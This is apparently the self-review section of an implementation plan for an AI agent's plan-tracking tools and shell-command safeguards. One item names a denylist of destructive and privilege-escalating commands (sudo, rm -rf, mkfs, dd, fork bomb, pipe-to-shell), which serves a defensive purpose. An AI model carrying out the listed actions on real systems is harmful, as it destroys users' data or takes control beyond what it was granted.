
> No commit — these files live in the user's home directory, outside the repo.

---

## Self-Review

**Spec coverage:**
- A1 PlanStore (model, single active, abandon-prior, auto-complete, onChange, persistence) → Task 2 + tests.
- A2 three tools (create_plan/update_plan_step/complete_plan, Safe tier) → Task 5.
- A3 context injection (buildActivePlanBlock, SystemInstructionParts.activePlan, order after ACTIVE MEMORY; server builds + wires plan_sync + sends on connect) → Task 3 (builder/order) + Task 6 (server wiring).
- A4 policy/playbook wiring → Task 8.
- A5 read-only Plan panel (store, widget, plan_sync handling, panel placement) → Task 7.
- B1 expanded allowlist → Task 4 (`WHITELIST_PREFIXES`).
- B2 denylist (sudo/su, rm -r/-f, mkfs, dd, fork bomb, power, chmod -R 777, root redirect, pipe-to-shell, killall) → Task 4 `DENY_PATTERNS` + tests.
- B3 anti-chaining allowlist → Task 4 `splitCommandSegments` + `isWhitelisted` + tests.
- B4 execution order denylist→allowlist→exec → Task 4 `runShellCommand` + Task 5 description.
- B5 honest framing → Task 5 description copy + spec.
- Testing (unit + manual) → Tasks 2,3,4 unit; Tasks 7,8 manual; typecheck gates on 5,6,7.

**Placeholder scan:** No TBD/TODO/"handle edge cases"/"similar to". All code and tests are concrete.

**Type consistency:** `Plan`/`PlanStep`/`PlanStepStatus`/`PlanStatus` identical across Task 2 (source), Task 3 (daemon import), Task 7 (UI local copy of the same shape). `planStore` methods `createPlan(goal, steps)`, `updateStep(stepId, status, note?)`, `completePlan()`, `getActivePlan()` used identically in Tasks 2, 5, 6. `buildActivePlanBlock(plan|undefined)` and `SystemInstructionParts.activePlan?: string` consistent across Tasks 3 and 6. `plan_sync` message shape `{ type, plan }` consistent across Task 6 (send) and Task 7 (receive). Daemon `param('array', desc, required, items)` signature matches existing usage in tool-agent.ts.
